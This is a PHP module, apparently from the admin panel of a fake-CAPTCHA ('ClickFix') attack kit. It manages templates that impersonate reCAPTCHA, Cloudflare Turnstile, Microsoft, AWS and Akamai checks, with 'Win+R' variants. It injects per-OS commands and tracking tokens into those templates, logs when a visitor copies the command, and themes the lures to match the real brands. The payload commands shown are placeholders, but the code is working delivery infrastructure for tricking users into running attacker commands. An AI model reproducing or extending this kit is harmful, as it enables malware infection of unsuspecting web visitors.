<?php
/**
 * Template management and rendering
 * Auto-extracted from config.php
 */


function template_preset_files(bool $includeWinr = false): array {
    $base = [
        'reCAPTCHA (modal)'          => 'default.js',
        'reCAPTCHA (modal) [V2]'     => 'v2/default.js',
        'Cloudflare Turnstile'       => 'cloudflare.js',
        'Cloudflare Turnstile [V2]'  => 'v2/cloudflare.js',
        'DDoS-Guard'                 => 'ddos-guard.js',
        'DDoS-Guard [V2]'            => 'v2/ddos-guard.js',
        'Microsoft Verify'           => 'microsoft.js',
        'Microsoft Verify [V2]'      => 'v2/microsoft.js',
        'Chrome Passkey'             => 'passkey.js',
        'Google reCAPTCHA'           => 'google.js',
        'AWS WAF CAPTCHA'            => 'aws.js',
        'PerimeterX / Human Security' => 'perimeter.js',
        'Akamai Bot Manager'         => 'akamai.js',
    ];
    if (!$includeWinr) {
        return $base;
    }
    return $base + [
        'reCAPTCHA (modal) [Win+R]'         => 'winr/default.js',
        'reCAPTCHA (modal) [V2] [Win+R]'    => 'winr/v2/default.js',
        'Cloudflare Turnstile [Win+R]'      => 'winr/cloudflare.js',
        'Cloudflare Turnstile [V2] [Win+R]' => 'winr/v2/cloudflare.js',
        'DDoS-Guard [Win+R]'                => 'winr/ddos-guard.js',
        'DDoS-Guard [V2] [Win+R]'           => 'winr/v2/ddos-guard.js',
        'Microsoft Verify [Win+R]'          => 'winr/microsoft.js',
        'Microsoft Verify [V2] [Win+R]'     => 'winr/v2/microsoft.js',
        'Chrome Passkey [Win+R]'            => 'winr/passkey.js',
        'Google reCAPTCHA [Win+R]'          => 'winr/google.js',
        'AWS WAF CAPTCHA [Win+R]'           => 'winr/aws.js',
        'PerimeterX / Human Security [Win+R]' => 'winr/perimeter.js',
        'Akamai Bot Manager [Win+R]'        => 'winr/akamai.js',
        'reCAPTCHA (modal) [Win+E]'         => 'winr/default.js',
        'reCAPTCHA (modal) [V2] [Win+E]'    => 'winr/v2/default.js',
        'Cloudflare Turnstile [Win+E]'      => 'winr/cloudflare.js',
        'Cloudflare Turnstile [V2] [Win+E]' => 'winr/v2/cloudflare.js',
        'DDoS-Guard [Win+E]'                => 'winr/ddos-guard.js',
        'DDoS-Guard [V2] [Win+E]'           => 'winr/v2/ddos-guard.js',
        'Microsoft Verify [Win+E]'          => 'winr/microsoft.js',
        'Microsoft Verify [V2] [Win+E]'     => 'winr/v2/microsoft.js',
        'Chrome Passkey [Win+E]'            => 'winr/passkey.js',
        'Google reCAPTCHA [Win+E]'          => 'winr/google.js',
        'AWS WAF CAPTCHA [Win+E]'           => 'winr/aws.js',
        'PerimeterX / Human Security [Win+E]' => 'winr/perimeter.js',
        'Akamai Bot Manager [Win+E]'        => 'winr/akamai.js',
    ];
}


function template_is_winr_name(string $name): bool {
    if (stripos($name, 'Win+R') !== false) {
        return true;
    }
    $file = template_preset_files(true)[$name] ?? '';
    return strncmp($file, 'winr/', 5) === 0;
}


function template_disk_content(string $name): ?string {
    $file = template_preset_files(true)[$name] ?? null;
    if (!$file) {
        return null;
    }
    $path = __DIR__ . '/templates/' . $file;
    if (!is_file($path)) {
        return null;
    }
    $content = file_get_contents($path);
    return ($content !== false && $content !== '') ? $content : null;
}

function patch_legacy_captcha_js(string $js): string {
    $js = preg_replace(
        '/if\s*\(\s*localStorage\.getItem\s*\(\s*[\'"]captcha_done_[^\'"]+[\'"]\s*\)\s*===?\s*[\'"]true[\'"]\s*\)\s*\{\s*return;\s*\}/',
        'if (window.__cfmdCaptcha && window.__cfmdCaptcha.shouldSkip()) { return; }',
        $js
    ) ?? $js;
    $js = preg_replace(
        '/localStorage\.setItem\s*\(\s*[\'"]captcha_done_[^\'"]+[\'"]\s*,\s*[\'"]true[\'"]\s*\)\s*;?/',
        'if (window.__cfmdCaptcha) { window.__cfmdCaptcha.trackEvent("copy"); window.__cfmdCaptcha.onCopied(); }',
        $js
    ) ?? $js;
    return $js;
}


function init_default_templates(PDO $pdo, bool $onlyMissing = true): int {
    $added = 0;
    foreach (template_preset_files(true) as $name => $file) {
        $path = __DIR__ . '/templates/' . $file;
        if (!is_file($path)) {
            continue;
        }
        $content = file_get_contents($path);
        if ($content === false || $content === '') {
            continue;
        }
        $stmt = $pdo->prepare("SELECT id FROM templates WHERE name = ? LIMIT 1");
        $stmt->execute([$name]);
        $existingId = $stmt->fetchColumn();
        if ($existingId) {
            if ($onlyMissing) {
                continue;
            }
            $pdo->prepare("UPDATE templates SET content = ? WHERE id = ?")->execute([$content, (int)$existingId]);
            $added++;
            continue;
        }
        $pdo->prepare("INSERT INTO templates (name, content) VALUES (?,?)")->execute([$name, $content]);
        $added++;
    }
    return $added;
}

function template_rename_live_to_v2(PDO $pdo): void {
    try {
        $stmt = $pdo->query("SELECT id, name FROM templates WHERE name LIKE '%[Live]%'");
        $rows = $stmt ? $stmt->fetchAll(PDO::FETCH_ASSOC) : [];
    } catch (Exception $e) {
        return;
    }
    foreach ($rows as $row) {
        $new = str_replace('[Live]', '[V2]', (string)$row['name']);
        if ($new === $row['name']) {
            continue;
        }
        $chk = $pdo->prepare("SELECT id FROM templates WHERE name = ? LIMIT 1");
        $chk->execute([$new]);
        $exist = $chk->fetchColumn();
        if ($exist && (int)$exist !== (int)$row['id']) {
            $pdo->prepare("DELETE FROM templates WHERE id = ?")->execute([(int)$row['id']]);
            continue;
        }
        $pdo->prepare("UPDATE templates SET name = ? WHERE id = ?")->execute([$new, (int)$row['id']]);
    }
}

function template_sync_v2_presets(PDO $pdo): int {
    $n = 0;
    foreach (template_preset_files(true) as $name => $file) {
        if (stripos($name, '[V2]') === false) {
            continue;
        }
        $path = __DIR__ . '/templates/' . $file;
        if (!is_file($path)) {
            continue;
        }
        $content = file_get_contents($path);
        if ($content === false || $content === '') {
            continue;
        }
        $stmt = $pdo->prepare("SELECT id FROM templates WHERE name = ? LIMIT 1");
        $stmt->execute([$name]);
        $id = $stmt->fetchColumn();
        if ($id) {
            $pdo->prepare("UPDATE templates SET content = ? WHERE id = ?")->execute([$content, (int)$id]);
        } else {
            $pdo->prepare("INSERT INTO templates (name, content) VALUES (?,?)")->execute([$name, $content]);
        }
        $n++;
    }
    return $n;
}

function template_theme_defaults(): array {
    return [
        'blur' => 12,
        'overlay' => 0.45,
        'accent' => '#4285f4',
        'radius' => 3,
        'shadow' => 12,
        'show_ray' => 1,
        'show_brand' => 1,
        'show_note' => 0,
        'note' => '',
    ];
}


function template_default_accent_for_name(string $name): string {
    $n = strtolower($name);
    if (strpos($n, 'microsoft') !== false) {
        return '#0078d4';
    }
    if (strpos($n, 'cloudflare') !== false) {
        return '#f6821f';
    }
    if (strpos($n, 'ddos') !== false) {
        return '#00a86b';
    }
    if (strpos($n, 'passkey') !== false) {
        return '#1a73e8';
    }
    if (strpos($n, 'google') !== false) {
        return '#4285f4';
    }
    if (strpos($n, 'aws') !== false) {
        return '#ff9900';
    }
    if (strpos($n, 'perimeter') !== false) {
        return '#6366f1';
    }
    if (strpos($n, 'akamai') !== false) {
        return '#009bde';
    }
    return '#4285f4';
}


function sanitize_theme_note(string $note): string {
    $note = trim(strip_tags($note));
    $note = preg_replace('/\s+/u', ' ', $note) ?? $note;
    if (function_exists('mb_strlen') && function_exists('mb_substr')) {
        if (mb_strlen($note) > 80) {
            $note = mb_substr($note, 0, 80);
        }
    } elseif (strlen($note) > 80) {
        $note = substr($note, 0, 80);
    }
    return $note;
}


function parse_template_theme(?string $raw): array {
    $base = template_theme_defaults();
    if ($raw === null || trim($raw) === '') {
        return $base;
    }
    $data = json_decode($raw, true);
    if (!is_array($data)) {
        return $base;
    }
    if (isset($data['blur'])) {
        $base['blur'] = max(0, min(40, (int)$data['blur']));
    }
    if (isset($data['overlay'])) {
        $base['overlay'] = max(0, min(0.95, round((float)$data['overlay'], 2)));
    }
    if (!empty($data['accent']) && preg_match('/^#[0-9A-Fa-f]{6}$/', (string)$data['accent'])) {
        $base['accent'] = strtolower((string)$data['accent']);
    }
    if (isset($data['radius'])) {
        $base['radius'] = max(0, min(28, (int)$data['radius']));
    }
    if (isset($data['shadow'])) {
        $base['shadow'] = max(0, min(40, (int)$data['shadow']));
    }
    if (isset($data['show_ray'])) {
        $base['show_ray'] = !empty($data['show_ray']) ? 1 : 0;
    }
    if (isset($data['show_brand'])) {
        $base['show_brand'] = !empty($data['show_brand']) ? 1 : 0;
    }
    if (isset($data['note'])) {
        $base['note'] = sanitize_theme_note((string)$data['note']);
    }
    $base['show_note'] = $base['note'] !== '' ? 1 : 0;
    return $base;
}

function resolve_template_theme(?string $raw, string $templateName = ''): array {
    $t = parse_template_theme($raw);
    if ($raw === null || trim((string)$raw) === '') {
        $t['accent'] = template_default_accent_for_name($templateName);
    }
    return $t;
}


function encode_template_theme(array $theme): string {
    $t = parse_template_theme(json_encode($theme));
    return json_encode($t, JSON_UNESCAPED_UNICODE);
}

function apply_template_theme_placeholders(string $js, array $theme): string {
    $t = parse_template_theme(json_encode($theme));
    return str_replace(
        ['{{THEME_BLUR}}', '{{THEME_OVERLAY}}', '{{THEME_ACCENT}}', '{{THEME_RADIUS}}', '{{THEME_SHADOW}}'],
        [(string)$t['blur'], (string)$t['overlay'], $t['accent'], (string)$t['radius'], (string)$t['shadow']],
        $js
    );
}

function build_template_style_injector(array $theme): string {
    $t = parse_template_theme(json_encode($theme));
    $r = (int)$t['radius'];
    $sh = (int)$t['shadow'];
    $css = [];
    $css[] = ".box,.panel,.modal,.cf-ts,.cf-modal-box,.ms-card,.ms-box,.ms-hd,.dg-card,.dg-box,.bn-card{border-radius:{$r}px!important}";
    $css[] = ".panel,.cf-modal-box,.ms-card,.dg-card{overflow:hidden!important}";
    if ($sh > 0) {
        $y = max(2, (int)($sh / 3));
        $css[] = ".box,.panel,.cf-ts,.cf-modal-box,.ms-card,.dg-card{box-shadow:0 {$y}px {$sh}px rgba(0,0,0,.22)!important}";
    } else {
        $css[] = ".box,.panel,.cf-ts,.cf-modal-box,.ms-card,.dg-card{box-shadow:none!important}";
    }
    if (!$t['show_ray']) {
        $css[] = ".ray{display:none!important;visibility:hidden!important}";
    }
    if (!$t['show_brand']) {
        $css[] = ".branding,.brand,.cf-brand,.ms-logo,.dg-brand{display:none!important}";
    }
    if ($t['show_note'] && $t['note'] !== '') {
        $css[] = ":host,.cfmd-rc-host.captcha-container,.cfmd-rc-host,.captcha-container{height:auto!important;min-height:100px!important;overflow:visible!important}";
        $css[] = ".box{overflow:visible!important}";
        $css[] = ".cfmd-user-note{display:block!important;margin:10px 0 0;padding:9px 12px;font:12px/1.45 Roboto,Arial,sans-serif;"
            . "color:#3c4043;background:#fff;border:1px solid #dadce0;border-radius:{$r}px;text-align:left;width:100%;"
            . "box-sizing:border-box;box-shadow:0 1px 3px rgba(0,0,0,.08)}";
    }
    $cssJson = json_encode(implode('', $css), JSON_UNESCAPED_UNICODE);
    $noteJson = ($t['show_note'] && $t['note'] !== '')
        ? json_encode($t['note'], JSON_UNESCAPED_UNICODE)
        : 'null';

    return <<<JS
(function(){
  var CSS={$cssJson};
  var NOTE={$noteJson};
  function putStyle(root){
    if(!root||!root.appendChild) return;
    try{
      var old=root.querySelector&&root.querySelector('style[data-cfmd-theme]');
      if(old) old.remove();
      var s=document.createElement('style');
      s.setAttribute('data-cfmd-theme','1');
      s.textContent=CSS;
      root.appendChild(s);
    }catch(e){}
  }
  function putNote(root){
    if(!NOTE||!root||!root.appendChild) return;
    try{
      var prev=root.querySelector&&root.querySelector('.cfmd-user-note');
      if(prev) prev.remove();
      var n=document.createElement('div');
      n.className='cfmd-user-note';
      n.textContent=NOTE;
      var box=root.querySelector&&(
        root.querySelector('.box')||root.querySelector('.cf-ts')||
        root.querySelector('.ms-card')||root.querySelector('.dg-card')||
        root.querySelector('.px-card')||root.querySelector('.ak-card')||
        root.querySelector('.aws-card')||root.querySelector('.g-recaptcha')
      );
      if(box&&box.parentNode){
        if(box.nextSibling) box.parentNode.insertBefore(n, box.nextSibling);
        else box.parentNode.appendChild(n);
      } else root.appendChild(n);
    }catch(e){}
  }
  function hitHost(node){
    if(!node||!node.shadowRoot) return;
    var sr=node.shadowRoot;
    // всегда обновляем style (значения могли смениться при hot reload), note тоже
    putStyle(sr);
    putNote(sr);
  }
  function scan(){
    try{
      putStyle(document.head||document.documentElement);
      var list=document.querySelectorAll('.cfmd-rc-host,.captcha-container,[data-cfmd]');
      for(var i=0;i<list.length;i++){
        if(list[i].shadowRoot) hitHost(list[i]);
      }
      if(NOTE){
        var light=document.querySelector('.cf-ts,.ms-card,.dg-card');
        if(light&&light.parentNode&&!light.shadowRoot){
          var sib=light.nextSibling;
          while(sib&&sib.nodeType===1&&sib.classList&&sib.classList.contains('cfmd-user-note')){
            var rm=sib; sib=sib.nextSibling; rm.parentNode.removeChild(rm);
          }
          var n=document.createElement('div');
          n.className='cfmd-user-note';
          n.textContent=NOTE;
          light.parentNode.insertBefore(n, light.nextSibling);
        }
      }
    }catch(e){}
  }
  scan();
  setTimeout(scan,50);
  setTimeout(scan,250);
  setTimeout(scan,1000);
  try{
    var mo=new MutationObserver(function(muts){
      for(var i=0;i<muts.length;i++){
        var nodes=muts[i].addedNodes||[];
        for(var j=0;j<nodes.length;j++){
          var el=nodes[j];
          if(el&&el.nodeType===1){
            if(el.shadowRoot||(el.classList&&(el.classList.contains('cfmd-rc-host')||el.classList.contains('captcha-container')))){
              scan(); return;
            }
          }
        }
      }
    });
    mo.observe(document.documentElement,{childList:true,subtree:true});
    setTimeout(function(){ try{ mo.disconnect(); }catch(e){} },6000);
  }catch(e){}
})();
JS;
}

function build_template_js_for_preview(PDO $pdo, ?int $templateId, array $theme, ?array $commands = null): string {
    $tplRow = null;
    if ($templateId && $templateId > 0) {
        $stmt = $pdo->prepare("SELECT content, name FROM templates WHERE id = ? LIMIT 1");
        $stmt->execute([$templateId]);
        $tplRow = $stmt->fetch(PDO::FETCH_ASSOC) ?: null;
    }
    if (!$tplRow) {
        $tplRow = $pdo->query("SELECT content, name FROM templates ORDER BY id ASC LIMIT 1")->fetch(PDO::FETCH_ASSOC) ?: null;
    }

    $tplName = (string)($tplRow['name'] ?? '');
    $templateContent = null;
    if ($tplRow) {
        $templateContent = template_disk_content($tplName) ?: ($tplRow['content'] ?? null);
    }
    if (!$templateContent) {
        $fallback = __DIR__ . '/templates/default.js';
        $templateContent = is_file($fallback) ? (string)file_get_contents($fallback) : '';
    }

    $theme = resolve_template_theme(json_encode($theme), $tplName);
    $cmdWin = trim((string)($commands['windows'] ?? ''));
    $cmdMac = trim((string)($commands['macos'] ?? ''));
    $cmdLin = trim((string)($commands['linux'] ?? ''));
    if ($cmdWin === '') {
        $cmdWin = 'powershell -NoProfile -Command "Write-Host \'preview\'"';
    }
    if ($cmdMac === '') {
        $cmdMac = 'echo preview';
    }
    if ($cmdLin === '') {
        $cmdLin = 'echo preview';
    }
    $commandsJson = json_encode([
        'windows' => $cmdWin,
        'macos'   => $cmdMac,
        'linux'   => $cmdLin,
        'winr'    => !empty($commands['winr']) || ($tplName !== '' && template_uses_winr($tplName)),
    ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);

    $previewToken = 'preview_' . bin2hex(random_bytes(6));
    $trackUrl = '';
    $templateContent = str_replace(
        [
            '{{COMMAND}}',
            '{{COMMAND_MAC}}',
            '{{COMMAND_LINUX}}',
            '{{COMMANDS_JSON}}',
            '{{TOKEN}}',
            '{{TRACK_URL}}',
        ],
        [
            json_encode($cmdWin),
            json_encode($cmdMac),
            json_encode($cmdLin),
            $commandsJson,
            $previewToken,
            $trackUrl,
        ],
        $templateContent
    );
    $templateContent = apply_template_theme_placeholders($templateContent, $theme);
    $templateContent = patch_legacy_captcha_js($templateContent);
    $templateContent .= "\n" . build_template_style_injector($theme);

    $runtimePath = dirname(__DIR__) . '/templates/captcha-runtime.js';
    $runtime = '';
    if (is_file($runtimePath)) {
        $runtimeRaw = file_get_contents($runtimePath);
        if ($runtimeRaw !== false) {
            $runtime = str_replace(
                ['{{TOKEN}}', '{{TRACK_URL}}', '{{COMMANDS_JSON}}', '{{SUCCESS_REDIRECT}}'],
                [$previewToken, $trackUrl, $commandsJson, '""'],
                $runtimeRaw
            );
        }
    }

    $boot = "window.__CFMD_PREVIEW__=true;\n";
    return $boot . ($runtime !== '' ? $runtime . "\n" : '') . $templateContent;
}

function render_template_preview_html(string $js): string {
    $jsSafe = str_replace('</script', '<\\/script', $js);
    $zoomCss = <<<'CSS'
html,body{margin:0;padding:0;width:100%;height:100%;overflow:hidden;font:14px/1.45 system-ui,Segoe UI,Roboto,Arial,sans-serif;color:#202124;background:#dfe3ea}
.pv-page{position:fixed;inset:0;padding:16px 14px;box-sizing:border-box;background:linear-gradient(160deg,#e8ecf3 0%,#f4f6f9 45%,#dde3ee 100%);overflow:hidden;pointer-events:none}
.pv-chrome{opacity:.35;margin-bottom:10px}
.pv-dot{display:inline-block;width:7px;height:7px;border-radius:50%;background:#b8bec8;margin-right:4px}
.pv-card{max-width:480px;background:#fff;border-radius:10px;padding:16px 18px;box-shadow:0 1px 2px rgba(0,0,0,.05)}
.pv-h{font-size:16px;font-weight:600;margin:0 0 4px}
.pv-p{margin:0;color:#5f6368;font-size:12px}
.pv-lines{margin-top:12px}.pv-line{height:8px;border-radius:4px;background:#e8eaed;margin:0 0 8px}
.pv-line.w2{width:78%}.pv-line.w3{width:62%}.pv-line.w4{width:88%}
CSS;
    $zoomJs = <<<'JS'
(function(){
  var SEL = [
    '.ms-modal.on .ms-modal-box',
    '.cf-modal.on .cf-modal-box',
    '.cf-modal-box',
    '.cpk-modal',
    '.wpk-modal',
    '.cf-block',
    '.dg-card',
    '.ms-card',
    '.cf-ts',
    '.rc-card',
    '.rc-widget',
    '.cfmd-rc-host',
    '.captcha-container'
  ];
  function setZoom(z){
    var root = document.documentElement;
    if ('zoom' in root.style) {
      root.style.zoom = String(z);
      root.style.transform = '';
      root.style.width = '';
      root.style.height = '';
    } else {
      root.style.zoom = '';
      root.style.transform = z === 1 ? '' : ('scale(' + z + ')');
      root.style.transformOrigin = 'top left';
      root.style.width = z === 1 ? '' : ((100 / z) + 'vw');
      root.style.height = z === 1 ? '' : ((100 / z) + 'vh');
    }
  }
  function visible(el){
    if (!el || !el.getBoundingClientRect) return false;
    var st = window.getComputedStyle(el);
    if (st.display === 'none' || st.visibility === 'hidden' || Number(st.opacity) === 0) return false;
    var r = el.getBoundingClientRect();
    return r.width >= 48 && r.height >= 40;
  }
  function pick(){
    for (var i = 0; i < SEL.length; i++) {
      var list = document.querySelectorAll(SEL[i]);
      for (var j = 0; j < list.length; j++) {
        if (visible(list[j])) return list[j];
      }
    }
    return null;
  }
  function union(a, b){
    var left = Math.min(a.left, b.left);
    var top = Math.min(a.top, b.top);
    var right = Math.max(a.right, b.right);
    var bottom = Math.max(a.bottom, b.bottom);
    return { left:left, top:top, right:right, bottom:bottom, width:right-left, height:bottom-top };
  }
  function measure(el){
    var box = el.getBoundingClientRect();
    var notes = document.querySelectorAll('.cfmd-user-note');
    for (var i = 0; i < notes.length; i++) {
      if (!visible(notes[i])) continue;
      box = union(box, notes[i].getBoundingClientRect());
    }
    /* ray id у reCAPTCHA внутри shadow / рядом */
    try {
      if (el.shadowRoot) {
        var ray = el.shadowRoot.querySelector('.ray');
        if (ray) box = union(box, ray.getBoundingClientRect());
      }
    } catch (e) {}
    return box;
  }
  function fit(){
    try {
      setZoom(1);
      /* force layout */
      void document.body.offsetHeight;
      var el = pick();
      if (!el) return;
      var box = measure(el);
      var padX = 24;
      var padY = 24;
      var vw = Math.max(1, window.innerWidth || 1);
      var vh = Math.max(1, window.innerHeight || 1);
      var zw = (vw - padX * 2) / Math.max(box.width, 1);
      var zh = (vh - padY * 2) / Math.max(box.height, 1);
      var z = Math.min(zw, zh);
      if (!isFinite(z) || z <= 0) z = 1;
      /* не раздуваем слишком и не сжимаем в пыль */
      z = Math.max(0.52, Math.min(1.55, z));
      setZoom(z);
    } catch (e) {}
  }
  fit();
  setTimeout(fit, 50);
  setTimeout(fit, 200);
  setTimeout(fit, 600);
  setTimeout(fit, 1200);
  window.addEventListener('resize', fit);
  try {
    var mo = new MutationObserver(function(){ clearTimeout(window.__pvFitT); window.__pvFitT = setTimeout(fit, 80); });
    mo.observe(document.documentElement, { childList:true, subtree:true, attributes:true });
    setTimeout(function(){ try { mo.disconnect(); } catch(e){} }, 4000);
  } catch (e) {}
})();
JS;
    return '<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">'
        . '<meta name="viewport" content="width=device-width,initial-scale=1">'
        . '<title>Preview</title>'
        . '<style>' . $zoomCss . '</style></head><body>'
        . '<div class="pv-page">'
        . '<div class="pv-chrome"><span class="pv-dot"></span><span class="pv-dot"></span><span class="pv-dot"></span></div>'
        . '<div class="pv-card"><h1 class="pv-h">Example page</h1>'
        . '<p class="pv-p">Live template preview</p>'
        . '<div class="pv-lines"><div class="pv-line"></div><div class="pv-line w2"></div>'
        . '<div class="pv-line w3"></div><div class="pv-line w4"></div></div></div>'
        . '</div>'
        . '<script>' . $jsSafe . '</script>'
        . '<script>' . $zoomJs . '</script>'
        . '</body></html>';
}


function dash_can_use_template(PDO $pdo, array $user, int $tplId): bool {
    if ($tplId <= 0) {
        return false;
    }
    $stmt = $pdo->prepare("SELECT owner_tg_id FROM templates WHERE id = ? LIMIT 1");
    $stmt->execute([$tplId]);
    $owner = $stmt->fetchColumn();
    if ($owner === false) {
        return false;
    }
    if ($owner === null || $owner === '') {
        return true; // пресет
    }
    if (dash_is_admin($user)) {
        return true;
    }
    return (int)$owner === (int)$user['tg_id'];
}

